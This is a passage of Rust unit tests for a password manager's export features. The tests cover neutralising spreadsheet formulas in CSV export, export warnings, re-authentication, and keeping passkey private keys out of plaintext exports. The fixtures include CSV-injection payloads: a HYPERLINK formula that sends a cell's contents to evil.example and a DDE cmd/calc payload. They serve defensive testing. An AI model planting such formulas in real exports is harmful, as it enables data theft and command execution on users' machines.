        // The password column is a cell another member controls too.
        assert_eq!(
            &row[4],
            "'=HYPERLINK(\"https://evil.example/?\"&F2,\"open\")"
        );
        assert_eq!(&row[5], "'@SUM(1+1)");
        assert_eq!(&row[7], "'- first bullet");
        assert_eq!(&row[8], "'\tTab");
        for cell in &row {
            assert!(!starts_like_spreadsheet_formula(cell), "{cell:?}");
        }
        assert!(export.security_warning.contains("7 cell(s)"));
        assert!(export.security_warning.contains("Do not re-import"));

        let plain = export_plaintext_csv_authorized(
            &sample_batch(),
            &auth,
            1,
            PlaintextCsvMode::SpreadsheetSafe,
        )
        .unwrap();
        let mut reader = csv::Reader::from_reader(plain.contents.as_bytes());
        let row = reader.records().next().unwrap().unwrap();
        assert_eq!(&row[1], "GitHub");
        assert_eq!(&row[3], "alice");
        assert_eq!(&row[4], "hunter2");
    }

    #[test]
    fn default_csv_mode_neutralises_formulas_unless_exact_is_requested() {
        assert_eq!(
            PlaintextCsvMode::default(),
            PlaintextCsvMode::SpreadsheetSafe
        );
        assert_eq!(
            PlaintextCsvMode::from_exact(false),
            PlaintextCsvMode::SpreadsheetSafe
        );
        assert_eq!(PlaintextCsvMode::from_exact(true), PlaintextCsvMode::Exact);

        let auth = ExportAuthorization::new(ExportFormat::PlaintextCsv, true, 1, 1).unwrap();
        let export = export_plaintext_csv_authorized(
            &formula_batch(),
            &auth,
            1,
            PlaintextCsvMode::default(),
        )
        .unwrap();
        let mut reader = csv::Reader::from_reader(export.contents.as_bytes());
        let row = reader.records().next().unwrap().unwrap();
        for cell in &row {
            assert!(!starts_like_spreadsheet_formula(cell), "{cell:?}");
        }
    }

    #[test]
    fn exact_csv_export_keeps_values_and_warns_about_formula_cells() {
        let auth = ExportAuthorization::new(ExportFormat::PlaintextCsv, true, 1, 1).unwrap();
        let export =
            export_plaintext_csv_authorized(&formula_batch(), &auth, 1, PlaintextCsvMode::Exact)
                .unwrap();
        let mut reader = csv::Reader::from_reader(export.contents.as_bytes());
        let row = reader.records().next().unwrap().unwrap();
        assert_eq!(&row[0], "\rShared");
        assert_eq!(&row[3], "+cmd|' /C calc'!A0");
        assert_eq!(&row[7], "- first bullet");
        assert!(
            export
                .security_warning
                .starts_with(PLAINTEXT_EXPORT_WARNING)
        );
        assert!(export.security_warning.contains("7 cell(s)"));
        assert!(
            export
                .security_warning
                .contains("Do not open it in a spreadsheet")
        );

        let plain =
            export_plaintext_csv_authorized(&sample_batch(), &auth, 1, PlaintextCsvMode::Exact)
                .unwrap();
        assert_eq!(plain.security_warning, PLAINTEXT_EXPORT_WARNING);
    }

    #[test]
    fn reauth_confirmation_bridges_to_export_authorization() {
        assert!(matches!(
            ReauthConfirmation::confirm(true, true, 0),
            Err(ImportError::ReauthRequired(_))
        ));
        let conf = ReauthConfirmation::confirm(true, true, 1_700_000_000).unwrap();
        assert!(
            conf.to_export_authorization(ExportFormat::PlaintextCsv, 1_700_000_050)
                .is_ok()
        );
        assert!(matches!(
            conf.to_export_authorization(
                ExportFormat::PlaintextCsv,
                1_700_000_000 + MAX_EXPORT_REAUTH_AGE_SECS + 1,
            ),
            Err(ImportError::Core(dern_core::Error::NotAuthorized(_)))
        ));
    }

    #[test]
    fn plaintext_exports_omit_passkey_private_keys_while_encrypted_backup_keeps_them() {
        use dern_core::encoding::Bytes;
        use dern_core::item::{CustomField, CustomFieldKind, CustomSection, ItemType};
        use dern_core::passkey::{PasskeyAlgorithm, PasskeyCredential};

        let mut batch = ImportBatch::new(ImportSource::BitwardenJson);
        let mut pk_pt = ItemPlaintext::new("GitHub Passkey", ItemType::parse("#Passkey").unwrap());
        pk_pt
            .fields
            .insert("privateKey".into(), "MIGH-PASSKEY-PRIVATE".into());
        pk_pt.fields.insert("rpId".into(), "github.com".into());
        let mut pk_item = ImportedItem::new("Personal", pk_pt);
        pk_item.passkeys.push(PasskeyCredential {
            rp_id: "github.com".into(),
            rp_name: Some("GitHub".into()),
            credential_id: Bytes::from(b"cred-1".as_slice()),
            user_handle: Bytes::from(b"uid-1".as_slice()),
            user_name: "alice".into(),
            user_display_name: None,
            algorithm: PasskeyAlgorithm::Es256,
            private_key: Bytes::from(b"MIGH-CRED-PRIVATE".as_slice()),
            public_key_cose: Bytes::from(b"pub".as_slice()),
            sign_count: 0,
            backup_eligible: true,
            backed_up: true,
            created_at: 1,
            updated_at: 1,
            extensions: None,
        });
        batch.push_item(pk_item);

        let mut login_pt = ItemPlaintext::new("Portal", ItemType::parse("#Login").unwrap());
        login_pt.fields.insert("username".into(), "alice".into());
        login_pt.sections.push(CustomSection {
            title: PASSKEY_SECTION_TITLE.into(),
            fields: vec![CustomField {
                label: "privateKey".into(),
                value: "MIGH-SECTION-PRIVATE".into(),
                kind: CustomFieldKind::Concealed,
            }],
        });
        batch.push_item(ImportedItem::new("Personal", login_pt));

        let mut ssh_pt = ItemPlaintext::new("Deploy Key", ItemType::parse("#SshKey").unwrap());
        ssh_pt
            .fields
            .insert("privateKey".into(), "OPENSSH-SSH-PRIVATE".into());
        batch.push_item(ImportedItem::new("Personal", ssh_pt));

        let cred_b64 = URL_SAFE_NO_PAD.encode(b"MIGH-CRED-PRIVATE");

        let csv_auth = ExportAuthorization::new(ExportFormat::PlaintextCsv, true, 1, 1).unwrap();
        let csv_out =
            export_plaintext_csv_authorized(&batch, &csv_auth, 1, PlaintextCsvMode::Exact).unwrap();
        assert!(!csv_out.contents.contains("MIGH-PASSKEY-PRIVATE"));
        assert!(!csv_out.contents.contains("MIGH-CRED-PRIVATE"));
        assert!(!csv_out.contents.contains(&cred_b64));
        assert!(!csv_out.contents.contains("MIGH-SECTION-PRIVATE"));
        assert!(csv_out.contents.contains("OPENSSH-SSH-PRIVATE"));

        let json_auth = ExportAuthorization::new(ExportFormat::PlaintextJson, true, 1, 1).unwrap();
        let json_out = export_plaintext_json_authorized(&batch, &json_auth, 1).unwrap();
        assert!(!json_out.contents.contains("MIGH-PASSKEY-PRIVATE"));
        assert!(!json_out.contents.contains("MIGH-CRED-PRIVATE"));
        assert!(!json_out.contents.contains(&cred_b64));
        assert!(!json_out.contents.contains("MIGH-SECTION-PRIVATE"));
        assert!(json_out.contents.contains("OPENSSH-SSH-PRIVATE"));

        let sealed = export_backup(&batch, "backup-pw", &BackupOptions::default()).unwrap();
        let (_header, restored) = import_backup(&sealed, "backup-pw").unwrap();
        assert_eq!(restored.vaults[0].items[0].passkeys.len(), 1);
        assert_eq!(
            restored.vaults[0].items[0]
                .plaintext
                .fields
                .get("privateKey"),
            Some(&"MIGH-PASSKEY-PRIVATE".to_owned())
        );
    }
}
